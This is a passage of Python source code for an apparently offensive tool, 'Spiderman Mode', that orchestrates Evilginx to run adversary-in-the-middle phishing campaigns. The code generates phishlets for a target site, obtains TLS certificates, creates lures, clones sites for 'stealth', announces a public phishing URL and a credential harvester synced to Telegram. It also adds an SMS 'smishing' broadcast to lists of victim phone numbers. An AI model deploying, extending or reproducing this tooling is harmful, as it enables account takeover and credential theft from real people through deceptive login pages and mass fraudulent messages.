                 print("[-] Failed to establish tunnel. Falling back to local.", flush=True)
                 use_tunnel = False
                 is_local = True

        if is_local:
            # Try to auto-detect public IP for a better experience than 'dissectx.local'
            # using .nip.io for wildcard subdomain support
            public_ip = None
            try:
                import urllib.request
                public_ip = urllib.request.urlopen('https://api.ipify.org', timeout=3).read().decode('utf8').strip()
            except:
                pass

            if custom_domain:
                fake_domain = custom_domain
            elif public_ip:
                # Use nip.io to enable subdomains on an IP (e.g. login.1.2.3.4.nip.io -> 1.2.3.4)
                fake_domain = f"{public_ip}.nip.io"
                print(f"[*] 🌐 Auto-Detected IP: Using Wildcard DNS {fake_domain}", flush=True)
            else:
                fake_domain = "dissectx.local"

            print(f"[*] 🏠 Local/IP Mode: Using {fake_domain}", flush=True)
            
            # Only manage hosts file if NOT using nip.io (which resolves real DNS)
            if "nip.io" not in fake_domain:
                self._manage_hosts_file(fake_domain, target_url)

            http_p = "80"
            https_p = "443"
            autocert = "off" # developer mode handles this
            
            self._free_port(80)
            self._free_port(443)
        elif is_vps and custom_domain:
            fake_domain = custom_domain
            print(f"[*] ☁️ VPS Mode: Using Real Domain {fake_domain}", flush=True)
            
            # Orchestrate VPS Infrastructure (CITADEL)
            orchestrator = VpsOrchestrator(fake_domain, abs_binary)
            orchestrator.setup()
            
            try:
                import urllib.request
                external_ip = urllib.request.urlopen('https://api.ipify.org', timeout=5).read().decode('utf8')
                print(f"[+] Detected Public IP: {external_ip}", flush=True)
            except:
                print("[!] Could not detect public IP. Check internet connectivity.", flush=True)
            
            try:
                # Check for SSL Certs existence
                cert_path = Path(f"/etc/letsencrypt/live/{fake_domain}/fullchain.pem")
                
                if not cert_path.exists() and "nip.io" not in fake_domain:
                     print(f"[+] Attempting to obtain SSL certs for {fake_domain}...", flush=True)
                     # Attempt to run Certbot automatically
                     # We use --standalone because nothing is running on port 80 yet (we haven't started nginx/evilginx)
                     subprocess.run(
                         ["certbot", "certonly", "--standalone", "--non-interactive", "--agree-tos", "-m", "admin@"+fake_domain, "-d", fake_domain, "-d", f"www.{fake_domain}"],
                         check=False
                     )
                     # Re-check
                     if cert_path.exists():
                         print(f"[+] SUCCESS: SSL Certificates obtained for {fake_domain}!", flush=True)

                if cert_path.exists():
                     autocert = "on"
                     print(f"[+] SSL Certificates found for {fake_domain}.", flush=True)
                else:
                     print(f"[!] WARNING: No SSL certificates found for {fake_domain}.", flush=True)
                     if "nip.io" in fake_domain:
                         print(
                             f"\n{'='*60}\n"
                             f"⚠️  SSL TRUST NOTICE (nip.io) ⚠️\n"
                             f"You are using an IP-based wildcard domain ({fake_domain}).\n"
                             f"Browsers will show 'NET::ERR_CERT_AUTHORITY_INVALID' or 'Privacy Error'.\n"
                             f"This CANNOT be bypassed automatically without a real domain.\n\n"
                             f"✅ SOLUTION: Connect your .com domain following DEPLOYMENT_GUIDE.md\n"
                             f"{'='*60}\n",
                             flush=True
                         )
            except: pass
            
            http_p = "8080" # Nginx will proxy from 80/443 to 8080
            https_p = "8081"
            self._free_port(8080)
        else:
            # Fallback to Local Mode if no domain/VPS provided
            is_local = True
            fake_domain = "dissectx.dev"
            print("[*] 🏠 No Tunnel/VPS configured. Defaulting to Local Development Mode.", flush=True)
            self._manage_hosts_file(fake_domain, target_url)
            http_p = "80"
            https_p = "443"
            autocert = "off"
            
            # FORCE RESET: Clear any stale VPS configurations
            # If we don't do this, a previous VPS run leaves 'config ipv4 external X.X.X.X'
            # which breaks local binding.
            self.input_queue.put("config ipv4 external \"\"") 
            self.input_queue.put("config ipv4 bind 127.0.0.1")
            
            self._free_port(80)
            self._free_port(443)

        self._free_port(4300) # Clean up Pinggy Debugger port
        
        # 2. Phishlet Generation (SYNC)
        # (phishlets_dir and abs_binary already defined above)
        
        pg = PhishletGenerator()
        phishlet_name, _ = pg.generate(target_url, phishlets_dir)
        
        if not phishlet_name:
            print("[-] Critical: Failed to generate phishlet. Aborting.", flush=True)
            return

        # 2b. Cleanup ALL other phishlets to avoid collisions
        print("[*] 🧹 Cleaning up phishlets directory...", flush=True)
        for pfile in phishlets_dir.glob("*.yaml"):
             if pfile.name != f"{phishlet_name}.yaml":
                  print(f"[*] Moving conflicting/extra phishlet: {pfile.name} to backup", flush=True)
                  backup_dir = abs_binary.parent.parent / "phishlets_backup"
                  backup_dir.mkdir(exist_ok=True)
                  try:
                      pfile.rename(backup_dir / pfile.name)
                  except: pass
        
        # Clean up legacy sub-backup if it exists
        legacy_backup = phishlets_dir / "backup"
        if legacy_backup.exists():
            import shutil
            shutil.rmtree(legacy_backup, ignore_errors=True)

        # 3. Launch & Configure (SYNC - BEFORE CLONE)
        print("[*] 🚀 Launching Evilginx Engine via Driver...", flush=True)
        # self.driver is already initialized!
        self.driver.start(clean_start=True, developer_mode=is_local) # Enable developer mode for local SS
        
        # 4. Background Clone (Pro Feature)
        if clone:
             print("[*] 🛡️  Static Cloning Mode: Initializing...", flush=True)
             # Note: We trigger this AFTER we have the real lure URL in the final section
             pass
        
        # DEBUG: List loaded phishlets to verify (Fix for "not found" error)
        # Wait a brief moment for startup and tunnel negotiation
        time.sleep(2) 
        
        print("[DEBUG] Verifying loaded phishlets...", flush=True)
        self.driver.send_command("phishlets")

        print(f"[*] ⚙️ Configuring for {phishlet_name}...", flush=True)
        
        # -----------------------------
        print("[*] Infrastructure ready (VPS/Domain/Local Mode)", flush=True)

        # -----------------------------
        
        # Update phishlet with late-bound domain
        try:
            p_path = phishlets_dir / f"{phishlet_name}.yaml"
            with open(p_path, 'r') as f:
                content = f.read()
            content = content.replace("{phish_domain}", fake_domain)
            with open(p_path, 'w') as f:
                f.write(content)
            print(f"[+] Phishlet updated with domain: {fake_domain}", flush=True)
        except Exception as e:
            print(f"[-] Failed to update phishlet domain: {e}", flush=True)

        # Scripted Interaction
        from urllib.parse import urlparse
        cmds = [
            f"config domain {fake_domain}",
            f"config ipv4 external {external_ip}",
            f"config ipv4 bind {bind_ip}", 
            f"config http_port {http_p}",
            f"config https_port {https_p}",
            f"config unauth_url https://{urlparse(target_url).netloc}", # Use BASE domain for unauth to avoid breaking redirect loops
            f"config autocert {autocert}",

            f"phishlets hostname {phishlet_name} {fake_domain}",
            f"phishlets enable {phishlet_name}",
            f"lures create {phishlet_name}",
            f"lures edit 0 path /", # Force clean root path
            "lures", # List to confirm
            f"lures get-url 0" # Assuming first one
        ]
        
        for c in cmds:
            self.driver.send_command(c)
            time.sleep(3) # Increased pace for robustness

        # User mentioned restart might be needed for port changes to stick in some versions
        print("[*] Restarting Evilginx to apply port configuration...", flush=True)
        self.driver.stop()
        time.sleep(2)
        self.driver.start(developer_mode=is_local)
        time.sleep(3)
            
        print("\n[+] 🕷️ SPIDERMAN OPERATION ACTIVE", flush=True)
        
        # Wait for lure capture
        time.sleep(1)
        
        final_url = ""
        if use_tunnel and self.tunnel and self.tunnel.public_url:
             path = ""
             if self.driver.last_lure_url:
                 from urllib.parse import urlparse
                 path = urlparse(self.driver.last_lure_url).path
             
             final_url = f"{self.tunnel.public_url}{path}" 
             print(f"[+] 🌍 PUBLIC PHISHING URL: {final_url}", flush=True)
             print(f"[+] LURE_URL: {final_url}", flush=True) 
        else:
             # In VPS mode with valid certs, default to HTTPS logic
             proto = "https" if (autocert == "on" or is_local) else "http"
             
             # If using nip.io fallback without certs, downgrade to HTTP
             if "nip.io" in fake_domain and autocert == "off":
                 proto = "http"

             port_suffix = ""
             # Add port suffix if not using standard 80/443
             current_p = http_p if proto == "http" else https_p
             
             # Logic fix: Don't show internal binding ports (8080/8081) if we are in VPS mode (nginx handles 80/443)
             should_show_port = True
             if is_vps:
                 should_show_port = False # Nginx fronts us on standard ports
             elif (proto == "http" and current_p == "80") or (proto == "https" and current_p == "443"):
                 should_show_port = False

             if should_show_port:
                 port_suffix = f":{current_p}"
                 
             path = ""
             if self.driver.last_lure_url:
                 from urllib.parse import urlparse
                 path = urlparse(self.driver.last_lure_url).path

             final_url = f"{proto}://{fake_domain}{port_suffix}{path}"
             print(f"[+] Phishing Lure deployed ({'VPS' if is_vps else 'Local'}): {final_url}", flush=True)
             print(f"[+] LURE_URL: {final_url}", flush=True)

        # 4b. Finalize Clone (if enabled)
        if clone and final_url:
            ce = CloningEngine()
            clone_index = ce.clone(target_url, final_url)
            if clone_index:
                print(f"[+] 🎭 STEALTH CLONE READY: {clone_index}", flush=True)
                print(f"[+] To use the clone, point victims to the local server or use it as a portal.", flush=True)
             
        print("[+] Telegram Sync: READY", flush=True)
        print("[+] Credential Harvester: ACTIVE (Parsing Logs)", flush=True)

        # 5. Local Bind Verification
        if is_local:
            print(f"[*] Verifying local bound port {http_p}...", flush=True)
            try:
                import socket
                for _ in range(10):
                    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                        if s.connect_ex(('127.0.0.1', int(http_p))) == 0:
                            print(f"[+] SUCCESS: Evilginx is listening on 127.0.0.1:{http_p}", flush=True)
                            break
                    time.sleep(1)
                else:
                     print(f"[!] WARNING: Could not detect Evilginx on {http_p}. Check RAW logs.", flush=True)
            except: pass
        else:
            # Tunnel/VPS modes might not need local verification or might use different ports
            pass

        # 6. PERSISTENCE LOOP
        print("[*] Entering Persistence Mode. Use Stop in Frontend or Ctrl-C here to exit.", flush=True)
        
        # Setup signal handler for clean exit
        def signal_handler(sig, frame):
            print("\n[*] 🛑 Termination signal received. Cleaning up...", flush=True)
            if self.driver:
                self.driver.stop()
            if self.tunnel:
                self.tunnel.stop()
            sys.exit(0)
            
        signal.signal(signal.SIGINT, signal_handler)
        signal.signal(signal.SIGTERM, signal_handler)

        try:
            while True:
                if self.driver.process and self.driver.process.poll() is not None:
                    print("[-] Evilginx process died unexpectedly. Exiting.", flush=True)
                    break
                time.sleep(5)
        except KeyboardInterrupt:
            signal_handler(None, None)

    def _manage_hosts_file(self, domain, target_url):
        """Prints guidance AND attempts to update /etc/hosts if running as root"""
        from urllib.parse import urlparse
        p = urlparse(target_url)
        orig_host = p.netloc
        
        domains_to_add = [domain, f"www.{domain}"]
        parts = orig_host.split('.')
        
        # Add common proxy subdomains to hosts to prevent 'unknown certificate' / 'illegal hostname' errors
        extra_subs = ["online", "secure", "login", "portal", "m", "account"]
        for s in extra_subs:
            domains_to_add.append(f"{s}.{domain}")

        if len(parts) > 2:
            domains_to_add.append(f"{parts[0]}.{domain}")
            
        # Deduplicate domains set
        domains_to_add = sorted(list(set(domains_to_add)))
            
        print("\n" + "="*50)
        print("🛠️  HOSTS FILE SYNCHRONIZATION")
        
        if os.getuid() == 0:
            print("[*] Detected ROOT privileges. Attempting automatic update...", flush=True)
            try:
                hosts_path = "/etc/hosts"
                with open(hosts_path, 'r') as f:
                    content = f.read()
                
                updated = False
                with open(hosts_path, 'a') as f:
                    for d in domains_to_add:
                        if d not in content:
                            f.write(f"\n127.0.0.1\t{d} # Added by HexStrike")
                            print(f"[+] Added to {hosts_path}: {d}", flush=True)
                            updated = True
                
                if not updated:
                    print("[*] All domain entries already exist in /etc/hosts.", flush=True)
                else:
                    print("[+] /etc/hosts updated successfully.", flush=True)
            except Exception as e:
                print(f"[-] Error updating /etc/hosts: {e}", flush=True)
        else:
             print("[!] NOT RUNNING AS ROOT. Manual update required.")
             
        # Always print summary for user visibility
        print("-"*50)
        for d in domains_to_add:
            print(f"127.0.0.1\t{d}")
        print("-"*50)
        print("="*50 + "\n")

    def _free_port(self, port):
        """Kills any process listening on specified port."""
        print(f"[*] 🧹 Cleaning up port {port}...", flush=True)
        try:
            # Check for processes on port
            cmd = f"lsof -t -i:{port}"
            pids = subprocess.check_output(cmd, shell=True).decode().split()
            
            for pid in pids:
                if pid:
                    print(f"[*] Killing stale process PID: {pid}", flush=True)
                    subprocess.run(f"kill -9 {pid}", shell=True, check=False)
            
            # Double check wait
            time.sleep(1)
        except subprocess.CalledProcessError:
            pass # No process found, clean
        except Exception as e:
            print(f"[-] clean-up warning: {e}", flush=True)

    def _get_tool_path(self, name):
        import shutil
        path = shutil.which(name)
        if path: return path
        
        # Fallback locations
        fallbacks = [
            os.path.expanduser(f"~/go/bin/{name}"),
            f"/usr/local/bin/{name}",
            f"/opt/homebrew/bin/{name}",
            f"/usr/bin/{name}"
        ]
        
        for f in fallbacks:
            if os.path.exists(f): return f
            
        return None

    def launch_interactive(self):
        """Manual interactive mode"""
        print(BANNER)
        # Check privileges
        if os.geteuid() != 0:
             print("[!] WARNING: Evilginx usually requires root for port 443 binding.")
        
        cmd = [str(BINARY_PATH), "-p", str(BINARY_PATH.parent / "phishlets")]
        subprocess.run(cmd, cwd=str(BINARY_PATH.parent))

def main():
    parser = argparse.ArgumentParser(description="Spiderman Mode - Evilginx Orchestrator")
    parser.add_argument("-t", "--target", help="Target URL (cloning)")
    parser.add_argument("-d", "--domain", help="Custom Domain (purchased or local label)", default=None)
    parser.add_argument("--vps", help="Active VPS Mode (direct IP binding)", action="store_true")
    parser.add_argument("--local", help="Active Local Mode (uses /etc/hosts)", action="store_true")
    parser.add_argument("--clone", help="Enable Static Site Cloning (Stealth Mode)", action="store_true")
    parser.add_argument("--telegram-token", help="Telegram Bot Token", default=None)
    parser.add_argument("--chat-id", help="Telegram Chat ID", default=None)
    
    # Smishing Args
    parser.add_argument("--smish", help="Enable Smishing Mode", action="store_true")
    parser.add_argument("--msg", help="SMS Message Template")
    parser.add_argument("--numbers", help="Target numbers (comma separated)")
    # Smishing API Args
    parser.add_argument("--sms-mode", help="Provider: adb, twilio, semaphore", default="adb")
    parser.add_argument("--sms-key", help="API Key / Token")
    parser.add_argument("--sms-user", help="API Username / SID")
    parser.add_argument("--sms-sender", help="Sender Name / ID")

    args = parser.parse_args()

    # Load Config from ~/.dissectx/config.json
    config_path = Path.home() / ".dissectx" / "config.json"
    custom_domain = args.domain
    is_vps = args.vps
    
    if config_path.exists():
        try:
            import json
            with open(config_path, 'r') as f:
                cfg = json.load(f)
                if cfg.get("custom_domain"):
                    custom_domain = cfg.get("custom_domain")
                    is_vps = True # Implicitly enable VPS mode if custom domain is set in config
                    print(f"[*] 🔧 Loaded Custom Domain from Config: {custom_domain}", flush=True)
        except Exception as e:
            print(f"[!] Failed to load config: {e}", flush=True)

    orchestrator = SpidermanOrchestrator(
        telegram_token=args.telegram_token or os.getenv("TELEGRAM_TOKEN"),
        chat_id=args.chat_id or os.getenv("TELEGRAM_CHAT_ID")
    )
    
    try:
        # Priority 1: Smishing Campaign (Standalone or Combined)
        if args.smish and args.msg and args.numbers:
            print(BANNER)
            
            api_config = {
                "apikey": args.sms_key,
                "token": args.sms_key, # Unified key/token
                "sid": args.sms_user,
                "sender": args.sms_sender
            }
            
            sg = SmishingGod(mode=args.sms_mode, api_config=api_config)
            nums = args.numbers.split(",")
            print(f"[*] 📱 Initializing Smishing Campaign ({args.sms_mode.upper()}) for {len(nums)} targets...")
            sg.broadcast(nums, args.msg)
            if not args.target:
                return # Exit if only smishing

        if args.target:
            orchestrator.auto_phish(
                target_url=args.target,
                custom_domain=custom_domain,
                is_vps=is_vps,
                is_local=args.local,
                clone=args.clone
            )
        else:
            orchestrator.launch_interactive()
    except KeyboardInterrupt:
        print("\n[*] Exiting...", flush=True)
        sys.exit(0)

if __name__ == "__main__":
    main()
